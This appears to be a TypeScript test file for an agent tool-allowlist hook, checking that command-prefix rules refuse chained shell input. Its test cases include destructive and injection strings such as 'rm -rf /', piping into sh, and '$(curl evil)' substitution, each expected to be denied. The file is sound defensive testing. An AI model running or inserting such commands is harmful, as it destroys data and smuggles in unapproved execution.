import { toolAllowed, toolAllowlistHooks, toolDenied } from "./tool-allowlist.js";

const bash = (command: string) => ({ name: "Bash", command });

test.each<[string, Parameters<typeof toolAllowed>[1], boolean]>([
    ["Read", { name: "Read" }, true],
    ["Read", { name: "ReadMore" }, false],
    ["Read", bash("ls"), false],
    ["mcp__ui", { name: "mcp__ui__show_page" }, true],
    ["mcp__ui__*", { name: "mcp__ui__show_page" }, true],
    ["mcp__ui", { name: "mcp__uix__show_page" }, false],
    ["mcp__ui__show_page", { name: "mcp__ui__ask" }, false],
    ["Bash(git log:*)", bash("git log"), true],
    ["Bash(git log:*)", bash("git log --oneline -5"), true],
    ["Bash(git log:*)", bash("git logs"), false],
    // A prefix never vouches for what is chained past it.
    ...["git log && rm -rf /", "git log; id", "git log | sh", "git log $(curl evil)", "git log `id`", "git log > /etc/x", "git log\nid"].map(
        (command): [string, ReturnType<typeof bash>, boolean] => ["Bash(git log:*)", bash(command), false],
    ),
    ["Bash(npm test)", bash("npm test"), true],
    ["Bash(npm test)", bash("npm test --watch"), false],
    // A narrowing this check cannot read allows nothing.
    ["Read(./src/**)", { name: "Read" }, false],
    ["WebFetch(domain:example.com)", { name: "WebFetch" }, false],
])("%s against %j: %p", (entry, call, allowed) => {
    expect(toolAllowed([entry], call)).toBe(allowed);
    expect(toolAllowed(["Grep", entry], call)).toBe(allowed);
    expect(toolDenied([entry], call)).toBe(allowed);
});

test("an empty list lets nothing run, and a skill entry denies no tool", () => {
    expect(toolAllowed([], { name: "Read" })).toBe(false);
    expect(toolDenied(["Skill(github)"], { name: "Skill" })).toBe(false);
});

test("the hook refuses a call off the list and lets a listed one through", async () => {
    const hook = toolAllowlistHooks(["Read", "Bash(npm test)"]).PreToolUse[0]?.hooks[0];
    const call = async (tool_name: string, tool_input: Record<string, string>) =>
        // SAFETY: the hook reads only these fields of its input; the rest of a real PreToolUse input is never consulted.
        await hook?.({ hook_event_name: "PreToolUse", tool_name, tool_input } as never);
    expect(await call("Read", { file_path: "/work/a" })).toEqual({});
    expect(await call("Bash", { command: "npm test" })).toEqual({});
    expect(await call("Bash", { command: "rm -rf /work" })).toMatchObject({ hookSpecificOutput: { permissionDecision: "deny" } });
});
